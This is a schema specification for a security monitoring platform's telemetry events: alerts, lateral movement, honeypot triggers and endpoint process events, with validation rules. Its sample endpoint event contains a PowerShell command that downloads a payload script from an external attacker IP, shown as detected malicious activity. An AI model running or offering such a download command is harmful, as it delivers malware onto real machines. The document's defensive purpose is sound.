# ThreatSaga — Telemetry Contracts
**Version:** 1.0
**Date:** 2026-03-05
**Scope:** Canonical event schema definitions for all signals entering the ThreatSaga platform.
**Consumers:** Triage Console, Intruder Presence Layer, Threat Intelligence Dashboard, Detection Engine, Audit System.

---

## Design Principles

1. **Single schema, multiple sources.** Every sensor (Suricata, Zeek, Wazuh, Decoy VM, CoffeeCommerce) emits into the same normalised envelope. The Signal Normaliser is responsible for translation — consumers never see raw sensor formats.
2. **Mandatory fields are immutable.** Optional fields may be absent; mandatory fields are always present or the event is rejected by the normaliser.
3. **ISO 8601 timestamps, UTC only.** All `timestamp` fields are `string` in ISO 8601 format with `Z` suffix. No local timezone offsets.
4. **Confidence is always a float `[0.0, 1.0]`.** Never a percentage integer. The UI maps this to opacity and border weight, not to a number badge.
5. **`data_source` distinguishes real from simulation.** This is the single field that separates live production events from CoffeeCommerce replay — every event carries it.

---

## Envelope (All Events)

Every event begins with a shared envelope before its type-specific payload.

```typescript
interface TelemetryEnvelope {
  event_type: EventType;                   // Discriminator — determines payload shape
  event_id: string;                        // UUID v4 — globally unique per event
  timestamp: string;                       // ISO 8601, UTC, e.g. "2026-03-05T12:15:22Z"
  data_source: 'real' | 'simulation';      // "simulation" = CoffeeCommerce replay
  schema_version: string;                  // "1.0" — semver for migration support
  sensor_id?: string;                      // Originating sensor identifier
  session_id?: string;                     // Groups events belonging to one attack session
}

type EventType =
  | 'alert'
  | 'intruder_movement'
  | 'decoy_trigger'
  | 'endpoint_event'
  | 'asset_risk_update'
  | 'threat_actor_match'
  | 'session_open'
  | 'session_close';
```

---

## Event Type 1: Alert

Emitted when a detection rule fires. Primary feed for the Triage Console.

```typescript
interface AlertEvent extends TelemetryEnvelope {
  event_type: 'alert';
  alert_id: string;                        // "AL-87234" — human-readable, sortable
  severity: 'critical' | 'high' | 'medium' | 'low';
  technique: string;                       // MITRE ATT&CK technique ID, e.g. "T1566.001"
  tactic: string;                          // MITRE ATT&CK tactic ID, e.g. "TA0001"
  source: AlertSource;
  asset: string;                           // Hostname of affected asset, e.g. "FINANCE-DC-01"
  asset_ip?: string;                       // IPv4 or IPv6
  confidence: number;                      // [0.0, 1.0]
  threat_actor?: string;                   // Known actor designation, e.g. "APT29"
  fused_narrative: string;                 // Pre-computed human-readable summary
  ioc_refs?: string[];                     // IOC IDs correlated to this alert
  parent_alert_id?: string;                // If this alert is a child of a prior event
  suppressed?: boolean;                    // True if an analyst has suppressed this alert
}

type AlertSource =
  | 'suricata'       // Network IDS
  | 'zeek'           // Network monitor
  | 'wazuh'          // Endpoint agent
  | 'decoy_vm'       // Honeypot system
  | 'correlation'    // Threat engine correlation rule
  | 'manual';        // Analyst-created
```

**Example:**
```json
{
  "event_type": "alert",
  "event_id": "550e8400-e29b-41d4-a716-446655440000",
  "timestamp": "2026-03-05T12:15:22Z",
  "data_source": "real",
  "schema_version": "1.0",
  "sensor_id": "suricata-edge-01",
  "session_id": "ATK-22",
  "alert_id": "AL-87234",
  "severity": "critical",
  "technique": "T1566.001",
  "tactic": "TA0001",
  "source": "suricata",
  "asset": "FINANCE-DC-01",
  "asset_ip": "10.0.1.45",
  "confidence": 0.91,
  "threat_actor": "APT29",
  "fused_narrative": "APT29 — Spearphishing Attachment — FINANCE-DC-01 — Accelerating"
}
```

**Mapped to UI components:**
- `alert_id`, `fused_narrative`, `severity`, `confidence` → `AlertCard` (Triage Console)
- `technique`, `tactic` → `AttackMatrix` kill chain highlight
- `threat_actor` → `ThreatActorPanel` context switch trigger
- `asset` → `IntruderPresenceMap` node state update

---

## Event Type 2: Intruder Movement

Emitted by the Intruder Tracker when lateral movement is detected between assets. Primary feed for `IntruderPresenceMap`.

```typescript
interface IntruderMovementEvent extends TelemetryEnvelope {
  event_type: 'intruder_movement';
  session_id: string;                      // Required — all movement tied to a session
  from_asset: string;                      // Source hostname
  from_ip?: string;
  to_asset: string;                        // Destination hostname
  to_ip?: string;
  method: MovementMethod;
  confidence: number;                      // [0.0, 1.0]
  attacker_ip?: string;                    // External origin IP if known
  dwell_time_seconds?: number;             // Time spent at from_asset before moving
  is_confirmed: boolean;                   // True = confirmed, False = suspected
}

type MovementMethod =
  | 'lateral_movement'       // Generic lateral movement
  | 'pass_the_hash'
  | 'pass_the_ticket'
  | 'remote_service'
  | 'smb_share'
  | 'rdp'
  | 'ssh'
  | 'wmi'
  | 'psexec'
  | 'unknown';
```

**Example:**
```json
{
  "event_type": "intruder_movement",
  "event_id": "550e8400-e29b-41d4-a716-446655440001",
  "timestamp": "2026-03-05T12:20:11Z",
  "data_source": "real",
  "schema_version": "1.0",
  "session_id": "ATK-22",
  "from_asset": "WEB-01",
  "from_ip": "10.0.0.10",
  "to_asset": "DB-01",
  "to_ip": "10.0.1.20",
  "method": "lateral_movement",
  "confidence": 0.77,
  "attacker_ip": "185.231.44.11",
  "dwell_time_seconds": 847,
  "is_confirmed": true
}
```

**Mapped to UI components:**
- `from_asset`, `to_asset`, `method`, `confidence` → `IntruderPresenceMap` edge creation and attacker node movement
- `dwell_time_seconds` → `IntruderPresenceMap` dwell pulse animation
- `session_id` → Groups all movement into a single attack session narrative

---

## Event Type 3: Decoy Trigger

Emitted by the decoy VM system when a honeypot is interacted with. Highest-confidence signal in the platform — only real attackers interact with decoys.

```typescript
interface DecoyTriggerEvent extends TelemetryEnvelope {
  event_type: 'decoy_trigger';
  decoy_id: string;                        // "DEC-SSH-01"
  decoy_type: DecoyType;
  attacker_ip: string;                     // The external IP that triggered the decoy
  attacker_port?: number;
  action: DecoyAction;
  credential_used?: string;               // Redacted hash if credential_probe
  session_id?: string;                    // Links to existing movement session if known
  confidence: number;                     // Always >= 0.95 for decoy triggers
}

type DecoyType =
  | 'ssh_service'
  | 'smb_share'
  | 'rdp_service'
  | 'web_form'
  | 'database_port'
  | 'api_endpoint';

type DecoyAction =
  | 'port_scan'
  | 'connection_attempt'
  | 'credential_probe'
  | 'file_access'
  | 'command_execution'
  | 'data_exfil_attempt';
```

**Example:**
```json
{
  "event_type": "decoy_trigger",
  "event_id": "550e8400-e29b-41d4-a716-446655440002",
  "timestamp": "2026-03-05T12:22:10Z",
  "data_source": "real",
  "schema_version": "1.0",
  "sensor_id": "decoy-vm-cluster-01",
  "session_id": "ATK-22",
  "decoy_id": "DEC-SSH-01",
  "decoy_type": "ssh_service",
  "attacker_ip": "185.231.44.11",
  "attacker_port": 52341,
  "action": "credential_probe",
  "confidence": 0.99
}
```

**Mapped to UI components:**
- Triggers `attackerState: 'honeypot-triggered'` in `IntruderPresenceMap`
- Honeypot node visual state changes to triggered (amber ring expansion)
- Toast notification: `HONEYPOT ACTIVATED — {decoy_id}`
- Creates `AlertEvent` with `source: 'decoy_vm'` and `severity: 'high'`

---

## Event Type 4: Endpoint Event (Wazuh)

Streaming telemetry from Wazuh agents on monitored endpoints. Used for Wazuh telemetry edges in `IntruderPresenceMap` and as context enrichment for alerts.

```typescript
interface EndpointEvent extends TelemetryEnvelope {
  event_type: 'endpoint_event';
  host: string;                            // "HR-LAPTOP-07"
  host_ip: string;
  process: string;                         // "powershell.exe"
  process_id: number;
  parent_process?: string;
  command?: string;                        // "Invoke-WebRequest ..."
  risk_score: number;                      // 0–100, computed by Wazuh rule
  rule_id?: string;                        // Wazuh rule ID
  rule_description?: string;
  file_path?: string;                      // If file operation
  network_dest_ip?: string;               // If network operation
  network_dest_port?: number;
  user?: string;                           // Executing user account
  session_id?: string;
}
```

**Example:**
```json
{
  "event_type": "endpoint_event",
  "event_id": "550e8400-e29b-41d4-a716-446655440003",
  "timestamp": "2026-03-05T12:24:01Z",
  "data_source": "real",
  "schema_version": "1.0",
  "sensor_id": "wazuh-agent-hr07",
  "session_id": "ATK-22",
  "host": "HR-LAPTOP-07",
  "host_ip": "10.0.2.55",
  "process": "powershell.exe",
  "process_id": 4821,
  "parent_process": "winword.exe",
  "command": "Invoke-WebRequest -Uri http://185.231.44.11/payload.ps1",
  "risk_score": 74,
  "user": "jsmith"
}
```

**Mapped to UI components:**
- `risk_score` → drives particle density on Wazuh telemetry edges in `IntruderPresenceMap`
- `host` → updates `compromiseProbability` on the matching network node
- `command` → surfaces in `OperationsCanvas` investigation mode process tree

---

## Event Type 5: Asset Risk Update

Emitted by the Threat Engine when the computed risk score for an asset changes. Drives `IntruderPresenceMap` node probability rings.

```typescript
interface AssetRiskUpdateEvent extends TelemetryEnvelope {
  event_type: 'asset_risk_update';
  asset: string;
  asset_ip: string;
  asset_criticality: 'crown-jewel' | 'high-business-impact' | 'standard';
  previous_risk_score: number;             // 0–100
  current_risk_score: number;             // 0–100
  contributing_alert_ids: string[];
  compromise_probability: number;         // [0.0, 1.0] — directly feeds node ring
}
```

---

## Event Type 6: Threat Actor Match

Emitted when the Threat Engine correlates current activity to a known threat actor profile.

```typescript
interface ThreatActorMatchEvent extends TelemetryEnvelope {
  event_type: 'threat_actor_match';
  actor_id: string;                        // Internal ID
  designation: string;                    // "APT29"
  aliases: string[];
  nation_state: string;                   // ISO 3166-1 alpha-3, e.g. "RUS"
  motivation: 'espionage' | 'financial' | 'destructive' | 'hacktivism';
  active_campaign: string;
  matched_ttps: string[];                 // ATT&CK technique IDs
  confidence: number;                     // [0.0, 1.0]
  last_ttp_match_timestamp: string;
}
```

---

## Event Type 7 & 8: Session Lifecycle

```typescript
interface SessionOpenEvent extends TelemetryEnvelope {
  event_type: 'session_open';
  session_id: string;
  initial_asset: string;
  initial_alert_id: string;
  attacker_ip?: string;
}

interface SessionCloseEvent extends TelemetryEnvelope {
  event_type: 'session_close';
  session_id: string;
  close_reason: 'contained' | 'analyst_closed' | 'signal_lost' | 'auto_timeout';
  duration_seconds: number;
  total_assets_reached: number;
  decoy_triggers: number;
}
```

---

## Validation Rules

| Field | Rule |
|-------|------|
| `timestamp` | Must parse as valid ISO 8601 with `Z` suffix. Reject if > 60s in the future. |
| `confidence` | Must be `float` in `[0.0, 1.0]`. Reject values > 1 or < 0. |
| `severity` | Must be one of the four enum values. Case-sensitive. |
| `event_type` | Must match one of the 8 defined types. Unknown types are quarantined, not rejected. |
| `schema_version` | Must match a supported version. Mismatched schemas routed to migration queue. |
| `session_id` | Format: `ATK-{n}` where n is a positive integer. |
| `alert_id` | Format: `AL-{n}`. |
| `decoy_id` | Format: `DEC-{type}-{n}`. |

---

## WebSocket Message Wrapper

Events are delivered to the dashboard over a persistent WebSocket connection.

```typescript
interface WSMessage {
  type: 'event' | 'heartbeat' | 'replay_start' | 'replay_end' | 'error';
  payload?: TelemetryEnvelope;            // Present when type === 'event'
  sequence: number;                       // Monotonically increasing per connection
  lag_ms?: number;                        // Time from sensor to WebSocket delivery
}
```

Heartbeat interval: 5 seconds. If no message received in 15 seconds, the UI shows a "SIGNAL DEGRADED" indicator in Zone Alpha.

---

*ThreatSaga Telemetry Contracts v1.0 — 2026-03-05*
*Single source of truth for all event schemas. Update this document before modifying any event structure.*
